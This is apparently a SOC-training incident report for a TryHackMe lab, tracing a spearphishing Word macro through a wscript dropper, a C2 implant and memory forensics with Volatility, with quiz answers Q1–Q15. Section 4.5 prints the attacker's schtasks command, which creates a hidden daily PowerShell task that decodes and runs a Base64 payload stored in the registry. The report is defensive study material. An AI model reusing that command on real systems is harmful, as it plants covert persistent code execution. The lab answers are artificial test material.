# Incident Investigation Report
## Project Storm 2 — Spearphishing, Malicious VBA Macro & Memory Forensics

---

| Field                | Details                                                                 |
|----------------------|-------------------------------------------------------------------------|
| **Report Title**     | Storm 2 – Spearphishing & Memory Forensics Investigation                |
| **Incident ID**      | STORM2-2026-001                                                         |
| **Report Date**      | December 2026                                                           |
| **Investigator**     | Viet Tai                                                                |
| **Classification**   | Confidential – Internal Use Only                                        |
| **Platform**         | Virtual Environment                                                     |
| **Target Company**   | Quick Logistics LLC                                                     |
| **Victim**           | Maxine Beck (`maxine.beck@quicklogisticcsorg[.]onmicrosoft[.]com`)      |
| **Threat Group**     | Storm                                                                   |

---

## Table of Contents

1. [Executive Summary](#1-executive-summary)
2. [Environment & Tools](#2-environment--tools)
3. [Investigation Methodology](#3-investigation-methodology)
4. [Findings & Evidence](#4-findings--evidence)
   - 4.1 [Spearphishing Email & Attachment Triage](#41-spearphishing-email--attachment-triage)
   - 4.2 [Malicious Macro Analysis (Olevba)](#42-malicious-macro-analysis-olevba)
   - 4.3 [Memory Forensics — Process Tree & Execution Chain](#43-memory-forensics--process-tree--execution-chain)
   - 4.4 [Memory Forensics — C2 Infrastructure & Artefact Paths](#44-memory-forensics--c2-infrastructure--artefact-paths)
   - 4.5 [Memory Forensics — Persistence Mechanism](#45-memory-forensics--persistence-mechanism)
5. [Attack Timeline](#5-attack-timeline)
6. [MITRE ATT&CK Mapping](#6-mitre-attck-mapping)
7. [Indicators of Compromise (IOCs)](#7-indicators-of-compromise-iocs)
8. [Impact Assessment](#8-impact-assessment)
9. [Recommended Response](#9-recommended-response)
10. [Lessons Learned](#10-lessons-learned)

---

## 1. Executive Summary

Following an earlier security incident attributed to the **Storm** threat group, **Quick Logistics LLC** enhanced its defensive posture. Despite these improvements, the adversary returned with updated tactics, techniques, and procedures (TTPs) aimed at the Human Resources department.

**Maxine Beck**, an HR Specialist at Quick Logistics LLC, received a spearphishing email from `westaylor23@outlook[.]com` disguised as a job application for an open position. The email contained a malicious Microsoft Word document (`Resume_WesleyTaylor.doc`, MD5: `52c4384a0b9e248b95804352ebec6c5b`). When Maxine opened the attachment from Microsoft Outlook, embedded **VBA macros** silently downloaded a Stage 2 JavaScript payload disguised as an image file (`update.png`) from `files[.]boogeymanisback[.]lol` and saved it locally as `C:\ProgramData\update.js`.

Microsoft Word (`WINWORD.EXE`, PID `1124`) spawned `wscript.exe` (PID `4260`) to execute `C:\ProgramData\update.js`. The Stage 2 script then fetched the Stage 3 C2 implant (`update.exe`) from the same server, saving it as `C:\Windows\Tasks\updater.exe` (PID `6216`), which initiated an outbound C2 connection to **`128.199.95.189:8080`**. Immediately after establishing the C2 callback, the attacker implanted a **Scheduled Task** (`Updater`) configured to run daily at `09:00`, executing a hidden, Base64-encoded PowerShell payload stored directly inside the Windows Registry (`HKCU:\Software\Microsoft\Windows\CurrentVersion\debug`).

**Conclusion:** Maxine Beck's workstation was fully compromised with an active C2 implant and fileless registry-backed persistence. Immediate host isolation, scheduled task and registry eradication, C2 IP/domain blocking, and system re-imaging are required.

---

## 2. Environment & Tools

### 2.1 Incident Environment

| Item               | Details                                                            |
|--------------------|--------------------------------------------------------------------|
| **Target Company** | Quick Logistics LLC                                                |
| **Victim User**    | Maxine Beck (`maxine.beck@quicklogisticcsorg[.]onmicrosoft[.]com`) |
| **Department**     | Human Resources                                                    |
| **OS**             | Windows (Virtual Machine)                                          |
| **Investigation**  | Offline email, macro, and physical memory dump analysis            |

### 2.2 Artefacts Provided

| Artefact                  | Description                                                             |
|---------------------------|-------------------------------------------------------------------------|
| Phishing Email (`.eml`)   | Raw spearphishing email targeting Maxine Beck                           |
| `Resume_WesleyTaylor.doc` | Malicious Word document extracted from the phishing email               |
| Memory Dump (`.raw`)      | Physical RAM image captured from Maxine Beck's compromised workstation  |

### 2.3 Tools Used

| Tool               | Purpose                                                                                  |
|--------------------|------------------------------------------------------------------------------------------|
| **grep**           | Case-insensitive text search used to extract email headers and filter command outputs    |
| **md5sum**         | Computes MD5 hashes of extracted attachments for threat intelligence correlation         |
| **Olevba**         | Extracts and analyses VBA (Visual Basic for Applications) macros from Microsoft Office documents |
| **Volatility 3**   | Python-based memory forensics framework used to inspect processes, network sockets, DLLs, and cached files in RAM |
| **strings**      | Extracts printable character sequences from the raw memory image to recover URLs and commands |

---

## 3. Investigation Methodology

The investigation combined **static email/document triage** with **live-state memory forensics** to trace the compromise from initial delivery to post-exploitation persistence:

1. **Email & Attachment Triage** — Inspected raw email headers using `grep` to identify the sender and recipient. Extracted `Resume_WesleyTaylor.doc` and generated its MD5 hash using `md5sum`.
2. **Macro Dissection (`Olevba`)** — Extracted embedded VBA macro code from the `.doc` file to uncover the Stage 2 download URL and local execution path (`C:\ProgramData\update.js`).
3. **Memory Forensics (`Volatility 3` & `strings`)** — Analysed the workstation's memory dump:
   - Used `windows.psscan` and `windows.pstree` to map the parent-child process hierarchy (`WINWORD.EXE` → `wscript.exe` → `updater.exe`).
   - Used `windows.netscan` and `windows.dlllist` to identify the C2 network socket (`128.199.95.189:8080`) and the full on-disk path of the C2 binary.
   - Used `windows.filescan` to locate the cached email attachment path inside Outlook's `INetCache` directory.
   - Used `strings` paired with `grep` to extract URLs and the `schtasks` persistence command from memory.

---

## 4. Findings & Evidence

### 4.1 Spearphishing Email & Attachment Triage

#### Q1 — Phishing Email Sender

**Method:** Used `grep` with the case-insensitive `-i` flag against the raw phishing email file to extract the `From:` header.

```bash
grep -i "from:" <email_file>
```

**Command breakdown:**
- `grep`: Searches plain-text files for lines matching a specified pattern.
- `-i`: Performs a case-insensitive match so variations like `From:`, `FROM:`, or `from:` are all captured.
- `"from:"`: Targets the email header field identifying the sender.

**Finding:** The email originated from an external Outlook address masquerading as job applicant Wesley Taylor.

| Item            | Value                       |
|-----------------|-----------------------------|
| Phishing Sender | `westaylor23@outlook[.]com` |

> **Answer Q1:** `westaylor23@outlook[.]com`

> 📁 **Evidence:** `Evidence/Q1_Artefacts.png`, `Evidence/Q1_Phishing_email.png`, `Evidence/Q1_Grep_get_sender_email.png`

---

#### Q2 — Victim Employee Email Address

**Method:** Applied the same `grep -i` approach, replacing `from:` with `to:` to identify the recipient header.

```bash
grep -i "to:" <email_file>
```


**Finding:**

| Item         | Value                                                  |
|--------------|--------------------------------------------------------|
| Victim Email | `maxine.beck@quicklogisticcsorg[.]onmicrosoft[.]com`   |

> **Answer Q2:** `maxine.beck@quicklogisticcsorg[.]onmicrosoft[.]com`

> 📁 **Evidence:** `Evidence/Q2_Grep_get_vicim_email.png`

---

#### Q3 & Q4 — Malicious Attachment Name & MD5 Hash

**Method:** Extracted the attached Word document from the phishing email and computed its MD5 cryptographic hash using `md5sum`.

```bash
md5sum Resume_WesleyTaylor.doc
```

**Command breakdown:**
- `md5sum`: Built-in Linux utility that computes and outputs the 128-bit MD5 message digest of a file, providing a unique fingerprint for IOC matching.

**Finding:**

| Item                  | Value                              |
|-----------------------|------------------------------------|
| Attachment Name       | `Resume_WesleyTaylor.doc`          |
| MD5 Hash              | `52c4384a0b9e248b95804352ebec6c5b` |

> **Answer Q3:** `Resume_WesleyTaylor.doc`  
> **Answer Q4:** `52c4384a0b9e248b95804352ebec6c5b`

> 📁 **Evidence:** `Evidence/Q4_Md5_hash_malicious_document.png`

---

### 4.2 Malicious Macro Analysis (Olevba)

#### Q5 — Stage 2 Payload Download URL

**Method:** Ran **Olevba** against `Resume_WesleyTaylor.doc` to extract and inspect embedded VBA macro streams for suspicious URLs and execution keywords.

```bash
olevba Resume_WesleyTaylor.doc
```

**Command breakdown:**
- `olevba`: Parses OLE2/OpenXML Microsoft Office files, extracts all VBA macro source code, and highlights suspicious keywords (such as `AutoOpen`, `Shell`, `WScript`, and URLs).

**Finding:** Olevba surfaced an obfuscated/suspicious URL used by the macro to fetch the Stage 2 payload, disguised with a `.png` extension to evade basic content filters:

```
https://files[.]boogeymanisback[.]lol/aa2a9c53cbb80416d3b47d85538d9971/update[.]png
```

> **Answer Q5:** `https[://]files[.]boogeymanisback[.]lol/aa2a9c53cbb80416d3b47d85538d9971/update[.]png`

> 📁 **Evidence:** `Evidence/Q5_Olevba_get_url.png`

---

#### Q7 — Full File Path of the Stage 2 Payload

**Method:** Reviewed the extracted macro code from Olevba, focusing on the line invoking `wscript.exe` to determine where the downloaded payload was written on disk before execution.

**Finding:** The macro writes the downloaded script to `C:\ProgramData\update.js` and invokes `wscript.exe` to execute it.

| Item               | Value                      |
|--------------------|----------------------------|
| Stage 2 File Path  | `C:\ProgramData\update.js` |

> **Answer Q7:** `C:\ProgramData\update.js`

> 📁 **Evidence:** `Evidence/Q7_Full_path_stage2_payload.png`

---

### 4.3 Memory Forensics — Process Tree & Execution Chain

#### Q6, Q8 & Q9 — Identifying `wscript.exe`, PID, and Parent PID (`WINWORD.EXE`)

**Method:** Used **Volatility 3** to scan for processes related to `update` and reconstruct the full process hierarchy in memory.

1. First, searched active/terminated processes with `windows.psscan`:

```bash
vol -f <file.raw> windows.psscan | grep update
```

**Command breakdown:**
- `vol -f <file.raw>`: Invokes Volatility 3 against the target memory dump file.
- `windows.psscan`: Scans physical memory for `EPROCESS` pool tags to list processes (including hidden or recently exited processes).
- `| grep update`: Filters the process list for entries containing `update`.

This revealed `updater.exe` (PID `6216`), which is the Stage 3 binary downloaded by the Stage 2 script — meaning its parent process had to be identified to find the Stage 2 executor.

2. Next, mapped parent-child relationships using `windows.pstree`:

```bash
vol -f <file.raw> windows.pstree
```

**Command breakdown:**
- `windows.pstree`: Displays running processes in a hierarchical tree format with `PID` (Process ID) and `PPID` (Parent Process ID), making it easy to trace execution lineage.

**Finding:** Tracing upward from `updater.exe` (PID `6216`, PPID `4260`) revealed the complete execution chain:

| Process       | PID    | PPID   | Role in Attack Chain                                      |
|---------------|--------|--------|-----------------------------------------------------------|
| `WINWORD.EXE` | `1124` | —      | Opened `Resume_WesleyTaylor.doc` and triggered VBA macro  |
| `wscript.exe` | `4260` | `1124` | Executed Stage 2 script (`C:\ProgramData\update.js`)      |
| `updater.exe` | `6216` | `4260` | Stage 3 C2 implant downloaded and launched by `wscript.exe` |

> **Answer Q6 (Stage 2 Executor Process):** `wscript.exe`  
> **Answer Q8 (Stage 2 Executor PID):** `4260`  
> **Answer Q9 (Parent PID — `WINWORD.EXE`):** `1124`

> 📁 **Evidence:** `Evidence/Q6_Vol_find_update.png`, `Evidence/Q6_Vol_find_parent_ps_update.png`

---

### 4.4 Memory Forensics — C2 Infrastructure & Artefact Paths

#### Q10 — URL Used to Download the Stage 3 Binary

**Method:** Extracted printable strings from the raw memory dump and filtered for the previously identified malicious domain `boogeymanisback`.

```bash
strings <file.raw> | grep 'boogeymanisback'
```

**Command breakdown:**
- `strings <file.raw>`: Scans the entire raw memory image for sequences of printable characters.
- `| grep 'boogeymanisback'`: Filters all extracted strings down to lines referencing the attacker's domain, surfacing URLs cached in process memory.

**Finding:** Recovered the Stage 3 executable download URL:

```
https://files[.]boogeymanisback[.]lol/aa2a9c53cbb80416d3b47d85538d9971/update[.]exe
```

> **Answer Q10:** `https[:]//files[.]boogeymanisback[.]lol/aa2a9c53cbb80416d3b47d85538d9971/update[.]exe`

> 📁 **Evidence:** `Evidence/Q10_Strings_get_url_download_binary.png`

---

#### Q11 & Q13 — C2 Process PID, IP Address, and Port

**Method:** Used Volatility 3's `windows.netscan` plugin filtered for `updater` to inspect active and historical network connections associated with the malicious binary.

```bash
vol -f <file.raw> windows.netscan | grep updater
```

**Command breakdown:**
- `windows.netscan`: Scans memory for network connection structures (`TCP/UDP` endpoints), outputting columns from left to right: Offset, Protocol, LocalAddr, LocalPort, ForeignAddr, ForeignPort, State, PID, Owner, Created.
- `| grep updater`: Isolates network sockets owned by `updater.exe`.

**Finding:** Confirmed `updater.exe` (PID `6216`) established an outbound C2 connection to `128.199.95.189` on port `8080`.

| Item         | Value                 |
|--------------|-----------------------|
| Process      | `updater.exe`         |
| PID          | `6216`                |
| C2 IP & Port | `128.199.95.189:8080` |

> **Answer Q11:** `6216`  
> **Answer Q13:** `128.199.95.189:8080`

> 📁 **Evidence:** `Evidence/Q11_PID_updater_exe.png`

---

#### Q12 — Full File Path of the C2 Binary

**Method:** Ran Volatility 3's `windows.dlllist` plugin to inspect the loaded modules and executable path of `updater.exe` (PID `6216`).

```bash
vol -f <file.raw> windows.dlllist --pid 6216
```

**Command breakdown:**
- `windows.dlllist`: Lists all Dynamic Link Libraries (DLLs) and the primary executable image path loaded into a process's virtual memory space.

**Finding:** The C2 binary was dropped and executed from `C:\Windows\Tasks\updater.exe` — a common staging directory writable by standard users.

> **Answer Q12:** `C:\Windows\Tasks\updater.exe`

> 📁 **Evidence:** `Evidence/Q12_Dlllist_file_path.png`

---

#### Q14 — Full File Path of the Malicious Attachment in Memory

**Method:** Used Volatility 3's `windows.filescan` plugin paired with a case-insensitive `grep` for `resume` to locate the `FILE_OBJECT` entry of the malicious attachment in memory.

```bash
vol -f <file.raw> windows.filescan | grep -i resume
```

**Command breakdown:**
- `windows.filescan`: Scans physical memory for `FILE_OBJECT` structures, revealing files that were open or cached on disk at the time of memory acquisition.
- `| grep -i resume`: Case-insensitively filters file paths matching `resume`.

**Finding:** Located the cached Outlook attachment path on drive `C:\`:

```
C:\Users\maxine.beck\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\WQHGZCFI\Resume_WesleyTaylor (002).doc
```

> **Answer Q14:** `C:\Users\maxine.beck\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\WQHGZCFI\Resume_WesleyTaylor (002).doc`

> 📁 **Evidence:** `Evidence/Q14_Full_path_attachment.png`

---

### 4.5 Memory Forensics — Persistence Mechanism

#### Q15 — Scheduled Task Persistence Command

**Method:** Since Windows scheduled tasks are created via `schtasks.exe`, `strings` was run on the memory dump and filtered case-insensitively for `schtask`.

```bash
strings <file.raw> | grep -i 'schtask'
```

**Command breakdown:**
- `strings <file.raw>`: Extracts ASCII/Unicode strings from RAM.
- `| grep -i 'schtask'`: Searches for `schtasks` command invocations left in command history, process memory, or script buffers.

**Finding:** Immediately after establishing the C2 callback, the attacker executed the following command to create a daily scheduled task:

```cmd
schtasks /Create /F /SC DAILY /ST 09:00 /TN Updater /TR 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NonI -W hidden -c "IEX ([Text.Encoding]::UNICODE.GetString([Convert]::FromBase64String((gp HKCU:\Software\Microsoft\Windows\CurrentVersion debug).debug)))"'
```

**Command breakdown:**
- `schtasks /Create`: Creates a new Windows Scheduled Task.
- `/F`: Forces creation and overwrites any existing task with the same name without prompting.
- `/SC DAILY /ST 09:00`: Schedules the task to execute **daily at 09:00**.
- `/TN Updater`: Names the task `Updater` to masquerade as a legitimate software update task.
- `/TR '...'`: Specifies the action to run — launches PowerShell non-interactively (`-NonI`) with a hidden window (`-W hidden`), reads a Base64-encoded Unicode payload from the Registry value `HKCU:\Software\Microsoft\Windows\CurrentVersion` (`debug`), decodes it in memory, and executes it via `IEX` (`Invoke-Expression`).

> **Answer Q15:** `schtasks /Create /F /SC DAILY /ST 09:00 /TN Updater /TR 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NonI -W hidden -c "IEX ([Text.Encoding]::UNICODE.GetString([Convert]::FromBase64String((gp HKCU:\Software\Microsoft\Windows\CurrentVersion debug).debug)))"'`

> 📁 **Evidence:** `Evidence/Q15_Strings_schedule_task.png`

---

## 5. Attack Timeline

```
[Initial Access]  Attacker (westaylor23@outlook[.]com) sends spearphishing email
                  └─ Target: maxine.beck@quicklogisticcsorg[.]onmicrosoft[.]com (HR)
                  └─ Lure: Job application for open position
                  └─ Attachment: Resume_WesleyTaylor.doc (MD5: 52c4384a0b9e248b95804352ebec6c5b)

[User Execution]  Maxine opens Resume_WesleyTaylor.doc from Microsoft Outlook
                  └─ Cached at: ...\INetCache\Content.Outlook\WQHGZCFI\Resume_WesleyTaylor (002).doc
                  └─ WINWORD.EXE (PID 1124) executes embedded VBA macro

[Stage 2 Drop]    VBA macro downloads Stage 2 script disguised as update.png
                  └─ URL: https[:]//files[.]boogeymanisback[.]lol/.../update[.]png
                  └─ Saved locally as: C:\ProgramData\update.js
                  └─ WINWORD.EXE (PID 1124) spawns wscript.exe (PID 4260)

[Stage 3 Drop]    wscript.exe executes C:\ProgramData\update.js
                  └─ Downloads Stage 3 binary: https[:]//files[.]boogeymanisback[.]lol/.../update[.]exe
                  └─ Saved locally as: C:\Windows\Tasks\updater.exe
                  └─ wscript.exe (PID 4260) spawns updater.exe (PID 6216)

[C2 Callback]     updater.exe (PID 6216) establishes C2 connection
                  └─ Destination: 128.199.95.189:8080

[Persistence]     Attacker implants fileless Scheduled Task persistence
                  └─ Task Name: Updater (runs daily at 09:00)
                  └─ Executes hidden PowerShell reading Base64 payload from Registry:
                     HKCU:\Software\Microsoft\Windows\CurrentVersion (value: debug)
```

---

## 6. MITRE ATT&CK Mapping

| Tactic            | Technique ID | Technique Name                                              | Evidence / Artefact                                       |
|-------------------|--------------|-------------------------------------------------------------|-----------------------------------------------------------|
| Initial Access    | T1566.001    | Phishing: Spearphishing Attachment                          | `Resume_WesleyTaylor.doc` via `westaylor23@outlook[.]com` |
| Execution         | T1204.002    | User Execution: Malicious File                              | Victim opened `.doc` attachment in Outlook                |
| Execution         | T1059.005    | Command and Scripting Interpreter: Visual Basic             | Malicious VBA macro inside `Resume_WesleyTaylor.doc`      |
| Execution         | T1059.007    | Command and Scripting Interpreter: JavaScript               | `wscript.exe` (PID 4260) running `C:\ProgramData\update.js` |
| Execution         | T1059.001    | Command and Scripting Interpreter: PowerShell               | Scheduled task invoking hidden Base64 PowerShell          |
| Persistence       | T1053.005    | Scheduled Task/Job: Scheduled Task                          | `schtasks /Create ... /TN Updater /ST 09:00`              |
| Defense Evasion   | T1027        | Obfuscated Files or Information                             | Base64-encoded payload in Registry                        |
| Defense Evasion   | T1112        | Modify Registry                                             | `HKCU:\Software\Microsoft\Windows\CurrentVersion` (`debug`) |
| Defense Evasion   | T1036        | Masquerading                                                | `.js` payload served as `update.png`; task named `Updater` |
| Command & Control | T1105        | Ingress Tool Transfer                                       | Download of `update.png` (`update.js`) and `update.exe`   |
| Command & Control | T1071.001    | Application Layer Protocol: Web Protocols                   | HTTPS payload staging & C2 traffic to `128.199.95.189:8080` |

---

## 7. Indicators of Compromise (IOCs)

> **Note:** All domains and URLs are defanged with `[.]` / `[:]` notation. These IOCs originate from a TryHackMe virtual environment and are for educational purposes only.

### Network & Email IOCs

| Indicator Type | Value                                                                                     | Role                              |
|----------------|-------------------------------------------------------------------------------------------|-----------------------------------|
| Email Address  | `westaylor23@outlook[.]com`                                                               | Phishing sender                   |
| Domain         | `files[.]boogeymanisback[.]lol`                                                           | Stage 2 & Stage 3 payload server  |
| URL (Stage 2)  | `https[:]//files[.]boogeymanisback[.]lol/aa2a9c53cbb80416d3b47d85538d9971/update[.]png`   | Stage 2 JavaScript payload        |
| URL (Stage 3)  | `https[:]//files[.]boogeymanisback[.]lol/aa2a9c53cbb80416d3b47d85538d9971/update[.]exe`   | Stage 3 C2 implant                |
| IP & Port      | `128.199.95.189:8080`                                                                     | C2 server                         |

### Host-Based & File IOCs

| Indicator Type | Value                                                                                              | Role                               |
|----------------|----------------------------------------------------------------------------------------------------|------------------------------------|
| File Name      | `Resume_WesleyTaylor.doc`                                                                          | Malicious macro-enabled document   |
| MD5 Hash       | `52c4384a0b9e248b95804352ebec6c5b`                                                                 | Hash of `Resume_WesleyTaylor.doc`  |
| File Path      | `C:\Users\maxine.beck\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\WQHGZCFI\Resume_WesleyTaylor (002).doc` | Outlook cached attachment |
| File Path      | `C:\ProgramData\update.js`                                                                         | Stage 2 JScript dropper            |
| File Path      | `C:\Windows\Tasks\updater.exe`                                                                     | Stage 3 C2 implant                 |
| Scheduled Task | `Updater` (Daily at `09:00`)                                                                       | Persistence task                   |
| Registry Key   | `HKCU:\Software\Microsoft\Windows\CurrentVersion` (value: `debug`)                                 | Fileless Base64 PowerShell payload |

---

## 8. Impact Assessment

| Impact Category     | Assessment                                                                                                    |
|---------------------|---------------------------------------------------------------------------------------------------------------|
| **Confidentiality** | **HIGH** — Active C2 channel (`128.199.95.189:8080`) gave the attacker interactive control over an HR workstation containing sensitive employee records, resumes, and corporate data. |
| **Integrity**       | **HIGH** — Malicious files dropped to `C:\ProgramData\` and `C:\Windows\Tasks\`, Windows Registry modified (`debug` value), and a persistent Scheduled Task (`Updater`) implanted. |
| **Availability**    | **LOW** — No destructive or ransomware activity was observed during the captured timeframe.                   |
| **Scope**           | Confirmed compromise of Maxine Beck's workstation; HR mailboxes and shared drives should be audited for lateral movement or credential harvesting. |
| **Persistence**     | **HIGH** — Even if `updater.exe` is deleted, the daily `09:00` Scheduled Task will re-execute the Registry-stored PowerShell payload. |

---

## 9. Recommended Response

### Immediate Containment

- **Isolate** Maxine Beck's workstation from the corporate network immediately to sever the active C2 session (`128.199.95.189:8080`).
- **Block** attacker infrastructure at the firewall, web proxy, and DNS layers:
  - `files[.]boogeymanisback[.]lol`
  - `128.199.95.189` (especially port `8080`)
  - Quarantine and block emails from `westaylor23@outlook[.]com`.
- **Reset** Maxine Beck's corporate credentials (`quicklogisticcsorg[.]onmicrosoft[.]com`) and revoke active M365/Outlook sessions.

### Eradication

- **Delete** the malicious Scheduled Task:
  ```cmd
  schtasks /Delete /TN Updater /F
  ```
- **Remove** the Registry-stored payload under `HKCU:\Software\Microsoft\Windows\CurrentVersion` (`debug` value).
- **Delete** all dropped artefacts from disk:
  - `C:\ProgramData\update.js`
  - `C:\Windows\Tasks\updater.exe`
  - `C:\Users\maxine.beck\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\WQHGZCFI\Resume_WesleyTaylor (002).doc`
- **Purge** the phishing email from all HR and corporate mailboxes.

### Recovery

- **Re-image** the compromised workstation from a trusted baseline due to active C2 access and Registry-based fileless persistence.
- **Hunt** across the environment for `52c4384a0b9e248b95804352ebec6c5b`, `C:\ProgramData\update.js`, `C:\Windows\Tasks\updater.exe`, scheduled task `Updater`, and connections to `128.199.95.189:8080`.

---

## 10. Lessons Learned

### Detection Opportunities

| Threat Behaviour                     | Detection Opportunity                                                                                              |
|--------------------------------------|--------------------------------------------------------------------------------------------------------------------|
| `WINWORD.EXE` spawning `wscript.exe` | Alert on Office applications (`WINWORD.EXE`, `EXCEL.EXE`) spawning script interpreters (`wscript.exe`, `cscript.exe`, `powershell.exe`) via Sysmon EID 1. |
| JScript execution from `ProgramData` | Monitor script execution (`wscript.exe`) targeting `.js` files inside `C:\ProgramData\`.                           |
| Executables in `C:\Windows\Tasks\`   | Alert on process creation or file writes (`Sysmon EID 1 / 11`) inside `C:\Windows\Tasks\`.                         |
| Fileless Registry Scheduled Tasks    | Alert on `schtasks /Create` commands referencing `powershell.exe`, `FromBase64String`, or Registry queries (`gp` / `Get-ItemProperty`). |
| Masqueraded payload extensions       | Inspect HTTP/HTTPS downloads where `.png` URLs deliver JavaScript or PE content (MIME-type mismatch).               |

### Preventive Controls

1. **Block VBA Macros from the Internet:** Enforce Microsoft Office Group Policy to block macros in documents originating from the Internet (Mark-of-the-Web).
2. **Restrict `wscript.exe`:** Disable or restrict Windows Script Host (`wscript.exe` / `cscript.exe`) via AppLocker or WDAC for non-administrative users.
3. **Email Attachment Sandboxing:** Detonate `.doc` / `.docm` attachments in an isolated sandbox before delivery to HR and Finance departments.
4. **PowerShell Script Block Logging:** Ensure Event ID `4104` is enabled and forwarded to the SIEM to capture decoded in-memory payloads.

---

*Report prepared as part of the **SOC Level 1 Incident Investigation Portfolio** | Storm 2*  
*All IOCs are defanged and sourced from a controlled virtual environment for educational purposes.*
